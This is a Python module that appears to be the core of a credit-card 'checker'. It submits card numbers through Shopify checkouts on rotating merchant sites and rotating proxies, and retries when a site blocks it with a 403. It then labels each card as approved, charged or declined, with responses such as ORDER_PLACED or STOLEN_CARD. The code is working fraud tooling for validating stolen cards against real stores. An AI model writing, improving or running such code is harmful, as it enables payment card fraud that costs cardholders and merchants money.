"""Checks — engine-backed. Runs Shopify checkout in-process."""
import random
import asyncio, itertools, logging, os, time
from engine import process_card, parse_cc
from proxies import PROXIES
from sites import SITES

logger = logging.getLogger(__name__)

MAX_CONCURRENT = int(os.getenv("MAX_CONCURRENT", "5"))
MIN_INTERVAL = float(os.getenv("MIN_INTERVAL", "0.25"))

_semaphore = None
_global_lock = None
_last_ts = 0.0
import random
# _site_cycle replaced with random.choice for per-request site rotation
_proxy_cycle = itertools.cycle(PROXIES) if PROXIES else None


def _init():
    global _semaphore, _global_lock
    if _semaphore is None: _semaphore = asyncio.Semaphore(MAX_CONCURRENT)
    if _global_lock is None: _global_lock = asyncio.Lock()


async def _throttle():
    global _last_ts
    async with _global_lock:
        now = time.monotonic()
        wait = MIN_INTERVAL - (now - _last_ts)
        if wait > 0: await asyncio.sleep(wait)
        _last_ts = time.monotonic()


def _next_site():
    return random.choice(SITES) if SITES else None


def _next_proxy():
    return next(_proxy_cycle) if _proxy_cycle else None


def _classify(r: dict) -> dict:
    """Map engine result -> prince vocabulary."""
    st = str(r.get("status", "")).upper()
    appr = bool(r.get("approved"))
    if st in ("ORDER_PAID", "CHARGED"): return {"Approved":"True","Charged":"True","Response":"ORDER_PLACED","Price":r.get("amount","0.00")+" "+r.get("currency","USD"),"Gate":r.get("gateway","Shopify"),"Time":r.get("time","")}
    if st in ("3DS_REQUIRED","INSUFFICIENT_FUNDS","INCORRECT_CVC","INVALID_CVC",
              "INCORRECT_ZIP","INVALID_ZIP","OTP_REQUIRED","ORDER_SUBMITTED"):
        return {"Approved":"True","Charged":"False","Response":st,
                "Price":(r.get("amount") or "0.00")+" "+(r.get("currency") or "USD"),
                "Gate":r.get("gateway","Shopify"),"Time":r.get("time","")}
    if st in ("CARD_DECLINED","DO_NOT_HONOR","INVALID_NUMBER","INCORRECT_NUMBER",
              "EXPIRED_CARD","STOLEN_CARD","LOST_CARD","CALL_ISSUER",
              "PROCESSING_ERROR","TRANSACTION_NOT_ALLOWED","AUTHENTICATION_ERROR"):
        return {"Approved":"False","Charged":"False","Response":st,
                "Price":(r.get("amount") or "0.00")+" "+(r.get("currency") or "USD"),
                "Gate":r.get("gateway","Shopify"),"Time":r.get("time","")}
    return {"Approved":"False","Charged":"False","Response":st or "ERROR",
            "Price":"0.00 USD","Gate":"Shopify","Time":r.get("time","")}


async def run_check(cc: str, site: str = None, sites: str = None) -> dict:
    t0 = time.time()
    _init()
    parsed = parse_cc(cc)
    if not parsed:
        return {"Approved":"False","CC":cc,"Charged":"False","Gate":"Shopify",
                "Price":"0.00 USD","Response":"BAD_CARD_FORMAT","Time":"0.0s"}
    async with _semaphore:
        await _throttle()
        if not site:
            site = _next_site()
        if not site:
            return {"Approved":"False","CC":cc,"Charged":"False","Gate":"Shopify",
                    "Price":"0.00 USD","Response":"NO_SITE","Time":"0.0s"}
        proxy = None  # direct from Heroku first; engine retries proxies on 403
        try:
            r = await asyncio.wait_for(process_card(parsed, proxy, site), timeout=22)
        except asyncio.TimeoutError:
            logger.warning(f"[engine] TIMEOUT for {site}")
            return {"Approved":"False","CC":cc,"Charged":"False","Gate":"Shopify",
                    "Price":"0.00 USD","Response":"ENGINE_TIMEOUT","Time":"22.0s"}
        except Exception as e:
            logger.error(f"[engine] {type(e).__name__}: {e}")
            return {"Approved":"False","CC":cc,"Charged":"False","Gate":"Shopify",
                    "Price":"0.00 USD","Response":f"EXC {str(e)[:60]}","Time":"0.0s"}
        out = _classify(r)
        out["CC"] = cc
        return out
